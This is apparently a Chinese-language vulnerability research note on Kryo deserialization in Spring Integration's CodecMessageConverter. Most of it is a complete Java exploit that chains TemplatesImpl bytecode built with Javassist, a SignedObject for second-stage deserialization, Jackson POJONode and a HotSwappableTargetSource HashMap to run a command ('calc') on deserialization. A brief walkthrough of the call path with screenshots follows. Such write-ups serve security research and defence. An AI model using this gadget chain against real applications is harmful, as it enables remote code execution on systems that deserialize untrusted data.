---
title: "Kryo反序列化"
slug: ufkxs0eow0ewh0n5
doc_id: 271992257
category: "漏洞研究"
path: "漏洞研究 / 组件"
created: 2026-05-31 06:13
updated: 2026-05-31 06:36
words: 6342
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/ufkxs0eow0ewh0n5
---
# 前言
<font style="color:rgb(35, 38, 59);background-color:rgba(255, 255, 255, 0.9);">Kryo是一个快速序列化/反序列化工具，依赖于字节码生成机制(底层使用了ASM库)，因此在序列化速度上有一定的优势，但正因如此，其使用也只能限制在基于JVM的语言上。</font>  
<font style="color:rgb(35, 38, 59);background-color:rgba(255, 255, 255, 0.9);">Kryo序列化出的结果，是其自定义的，独有的一种格式。由于其序列化出的结果是二进制的，也即byte[]，因此像redis这样可以存储二进制数据的存储引擎是可以直接将Kryo序列化出来的数据存进去。当然你也可以选择转换成String的形式存储在其他存储引擎中（性能有损耗）</font>

<font style="color:rgb(35, 38, 59);background-color:rgba(255, 255, 255, 0.9);"></font>

<font style="color:rgb(35, 38, 59);background-color:rgba(255, 255, 255, 0.9);">Kryo反序列化遇到的不多，不常见，并且利用难度大，这篇文章就不深入分析了，带大家了解一下</font>

<font style="color:rgb(35, 38, 59);background-color:rgba(255, 255, 255, 0.9);"></font>

# <font style="color:rgb(35, 38, 59);background-color:rgba(255, 255, 255, 0.9);">环境</font>
```plain
<dependency>
    <groupId>com.esotericsoftware</groupId>
    <artifactId>kryo</artifactId>
    <version>5.2.0</version>
</dependency>
<dependency>
    <groupId>org.springframework</groupId>
    <artifactId>spring-messaging</artifactId>
    <version>5.3.18</version>
</dependency>
<dependency>
    <groupId>org.springframework.integration</groupId>
    <artifactId>spring-integration-core</artifactId>
    <version>5.3.1.RELEASE</version>
</dependency>
<dependency>
    <groupId>org.javassist</groupId>
    <artifactId>javassist</artifactId>
    <version>3.28.0-GA</version>
</dependency>
```

# 利用链分析
## exp
先给出exp，后续跟着exp分析就行了

```plain
package moon5.fun;

import com.esotericsoftware.kryo.Kryo;
import com.fasterxml.jackson.databind.node.POJONode;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.org.apache.xpath.internal.objects.XString;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import javassist.CtNewConstructor;
import org.objenesis.strategy.StdInstantiatorStrategy;
import org.springframework.aop.target.HotSwappableTargetSource;
import org.springframework.integration.codec.CodecMessageConverter;
import org.springframework.integration.codec.kryo.MessageCodec;
import org.springframework.messaging.Message;
import org.springframework.messaging.MessageHeaders;
import org.springframework.messaging.support.GenericMessage;

import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Array;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.security.*;
import java.util.Base64;
import java.util.HashMap;

public class KryoExp {
    public static void main(String[] args) throws Exception {
        Kryo kryo = new Kryo();
        kryo.setRegistrationRequired(false);
        kryo.setInstantiatorStrategy(new StdInstantiatorStrategy());
        // 二次反序列化
        ClassPool pool = ClassPool.getDefault();
        CtClass ctClass = pool.makeClass("EvilGeneratedByJavassist");
        ctClass.setSuperclass(pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet"));
        CtConstructor ctConstructor = CtNewConstructor.make("public EvilGeneratedByJavassist(){Runtime.getRuntime().exec(\"calc\");}", ctClass);
        ctClass.addConstructor(ctConstructor);
        byte[] byteCode = ctClass.toBytecode();

        Templates templates = new TemplatesImpl();
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());
        setFieldValue(templates, "_name", "whatever");
        setFieldValue(templates, "_bytecodes", new byte[][]{byteCode});

        POJONode pojoNode1 = new POJONode(templates);
        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException("whatever");
        setFieldValue(badAttributeValueExpException, "val", pojoNode1);

        // 初始化 SignedObject
        KeyPairGenerator keyPairGenerator;
        keyPairGenerator = KeyPairGenerator.getInstance("DSA");
        keyPairGenerator.initialize(1024);
        KeyPair keyPair = keyPairGenerator.genKeyPair();
        PrivateKey privateKey = keyPair.getPrivate();
        Signature signingEngine = Signature.getInstance("DSA");
        // 设置二次反序列化入口
        SignedObject signedObject = new SignedObject(badAttributeValueExpException, privateKey, signingEngine);

        // 一次反序列化
        POJONode pojoNode2 = new POJONode(signedObject);
        HotSwappableTargetSource h1 = new HotSwappableTargetSource(pojoNode2);
        HotSwappableTargetSource h2 = new HotSwappableTargetSource(new XString("whatever"));

        // 手动构造 HashMap 以防触发正向利用链
        HashMap hashMap = new HashMap();
        setFieldValue(hashMap, "size", 2);
        Class nodeC;
        try {
            nodeC = Class.forName("java.util.HashMap$Node");
        } catch (ClassNotFoundException e) {
            nodeC = Class.forName("java.util.HashMap$Entry");
        }
        Constructor<?> nodeCons = nodeC.getDeclaredConstructor(int.class, Object.class, Object.class, nodeC);
        nodeCons.setAccessible(true);
        Object tbl = Array.newInstance(nodeC, 2);
        Array.set(tbl, 0, nodeCons.newInstance(0, h1, h1, null));
        Array.set(tbl, 1, nodeCons.newInstance(0, h2, h2, null));
        setFieldValue(hashMap, "table", tbl);
        //String serial = serial(hashMap);
        //System.out.println(serial);
        CodecMessageConverter codecMessageConverter = new CodecMessageConverter(new MessageCodec());
        // 序列化
        GenericMessage genericMessage = new GenericMessage(hashMap);
        byte[] decodemsg = (byte[]) codecMessageConverter.fromMessage(genericMessage, null);
        // 反序列化
        Message<?> messagecode = codecMessageConverter.toMessage(decodemsg, (MessageHeaders) null);
        messagecode.getPayload();
    }
    public static String serial(Object o) throws IOException, NoSuchFieldException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
//        Field writeReplaceMethod = ObjectStreamClass.class.getDeclaredField("writeReplaceMethod");
//        writeReplaceMethod.setAccessible(true);
        oos.writeObject(o);
        oos.close();

        String base64String = Base64.getEncoder().encodeToString(baos.toByteArray());
        return base64String;

    }
    public static void setFieldValue(Object obj, String name, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);
    }
}
```

## 分析
漏洞点在org.springframework.integration.codec.CodecMessageConverter#toMessage

此处会调用decode方法对传入的二进制进行解码

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780208722954-fd256d72-7f0a-42e5-a68c-52a7e276dbfa.png)

进入org.springframework.integration.codec.kryo.PojoCodec#doDecode方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780209001240-eee62c72-d564-49b3-b054-07a029d5542d.png)

这里会触发readObject，进入看看

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780209114724-c3c0df47-e6a1-4473-b067-659078ffa659.png)

这里可以看出存在二次反序列化，进入com.esotericsoftware.kryo.serializers.MapSerializer#read

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780209335263-7deef2b7-f68d-4f1b-b377-4963c999cf28.png)<font style="color:rgb(35, 38, 59);background-color:rgba(255, 255, 255, 0.9);">这个map是我们的恶意map，通过触发equals方法来触发我们之后一系列的链子，这个之后的链子就是我们的jackson链，就不多说了，到此为止....</font>
